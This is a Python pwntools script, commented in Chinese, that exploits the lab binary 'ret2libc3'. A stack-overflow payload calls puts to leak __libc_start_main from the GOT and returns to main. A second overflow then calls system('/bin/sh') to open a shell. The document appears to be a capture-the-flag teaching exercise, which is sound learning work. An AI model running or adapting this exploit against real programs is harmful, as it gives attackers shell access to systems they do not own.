#!/usr/bin/env python3
"""ret2libc3：无 system、无 "/bin/sh"，需要先泄露 libc 基址。

两阶段：
    阶段 1：puts(puts@got 或 __libc_start_main@got)，随后 ret2main
    阶段 2：根据泄露地址计算 libc 基址，调用 system("/bin/sh")

注意：第一次进入 main 时缓冲区在 ebp-0x6c；通过 ret 二次进入 main 时，
栈对齐差 8 字节，缓冲区落在 ebp-0x64，因此第二阶段偏移为 0x64+4。
"""
from pwn import ELF, args, flat, p32, u32

from common import LIBC32, prove_shell, show, start, target

elf = target("ret2libc3")
libc = ELF(str(LIBC32), checksec=False)

OFFSET_FIRST = 0x6C + 4
OFFSET_SECOND = 0x64 + 4

PUTS_PLT = elf.plt["puts"]
MAIN = elf.symbols["main"]
LIBC_START_MAIN_GOT = elf.got["__libc_start_main"]

sh = start("ret2libc3")
sh.recvuntil(b"!?")

stage1 = flat(b"A" * OFFSET_FIRST, PUTS_PLT, MAIN, LIBC_START_MAIN_GOT)
sh.sendline(stage1)

leak = u32(sh.recvn(4))
libc_base = leak - libc.symbols["__libc_start_main"]
system = libc_base + libc.symbols["system"]
binsh = libc_base + next(libc.search(b"/bin/sh"))

print(f"[+] __libc_start_main = {leak:#x}")
print(f"[+] libc base         = {libc_base:#x}")
print(f"[+] system            = {system:#x}")
print(f"[+] /bin/sh           = {binsh:#x}")

sh.recvuntil(b"!?")
stage2 = flat(b"A" * OFFSET_SECOND, system, 0xDEADBEEF, binsh)
sh.sendline(stage2)

if args.INTERACTIVE:
    sh.interactive()
else:
    show(prove_shell(sh))
